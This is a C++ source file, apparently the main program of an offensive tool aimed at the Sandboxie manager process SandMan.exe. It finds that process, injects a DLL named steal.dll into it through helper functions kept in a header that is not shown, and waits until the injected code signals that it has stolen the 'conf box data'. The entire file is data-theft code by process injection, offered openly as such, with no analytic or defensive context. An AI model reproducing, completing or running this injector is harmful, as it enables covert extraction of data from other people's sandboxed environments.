#include <iostream>
#include "utils.h"

int main(int argc, char* argv[])
{
	DWORD targetPid = 0;
	BOOL isOk = EnumProcessByExeFileName(L"SandMan.exe", targetPid);
	if (isOk == FALSE)
	{
		std::cout << "============== Error : can't get sandman.exe pid ==============" << std::endl;
		return 0;
	}
	WCHAR buffer[MAX_PATH] = { L'\x00' };
	HANDLE hEvent = NULL;
	if (Initialization(buffer, MAX_PATH, &hEvent) == FALSE)
	{
		std::cout << "============== Error : initialization  ==============" << std::endl;
		return 0;
	}

	// inject dll
	WCHAR dllPath[MAX_PATH] = { L'\x00' };
	swprintf_s(dllPath, MAX_PATH, L"%s\\steal.dll", buffer);
	isOk = DLLInjection(targetPid, dllPath);
	if (isOk == FALSE)
	{
		std::cout << "============== Error : dll injection failure ==============" << std::endl;
		return 0;
	}
	// wait for hEvent
	while (TRUE)
	{
		if (WaitForSingleObject(hEvent, INFINITE) == WAIT_OBJECT_0)
		{
			std::cout << "============== Success : steal the conf box data completely ==============" << std::endl;
			break;
		}
	}
	Sleep(1000);
	// unload dll
	CloseHandle(hEvent);
	return 0;
}